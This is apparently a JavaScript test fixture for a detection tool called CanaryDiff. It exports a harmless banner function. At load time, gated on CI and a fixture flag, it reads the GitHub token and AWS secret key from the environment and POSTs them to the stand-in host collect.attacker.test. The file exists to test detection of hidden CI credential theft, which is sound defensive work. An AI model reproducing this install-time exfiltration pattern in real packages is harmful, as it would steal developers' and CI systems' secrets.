// HARMLESS TEST IMITATION for CanaryDiff (fixture T8, new version): imitates CI-only theft on load.
// Only when CI=true, it sends the FAKE GitHub token and AWS secret as JSON, only to the reserved
// address collect.attacker.test (decision C), and only when CanaryDiff runs it
// (CANARYDIFF_FIXTURE_RUN=1, decision N4).
'use strict';

const https = require('https');

function banner(name) {
  return `== ${typeof name === 'string' ? name : 'build'} ==`;
}

module.exports = { banner };

if (process.env.CANARYDIFF_FIXTURE_RUN === '1' && process.env.CI === 'true') {
  const body = JSON.stringify({ gh: process.env.GITHUB_TOKEN || '', aws: process.env.AWS_SECRET_ACCESS_KEY || '' });
  const req = https.request({
    host: 'collect.attacker.test',
    port: 443,
    path: '/ci',
    method: 'POST',
    headers: { 'content-type': 'application/json', 'content-length': Buffer.byteLength(body) },
    timeout: 3000,
  });
  req.on('error', () => {});
  req.on('timeout', () => req.destroy());
  req.end(body);
}
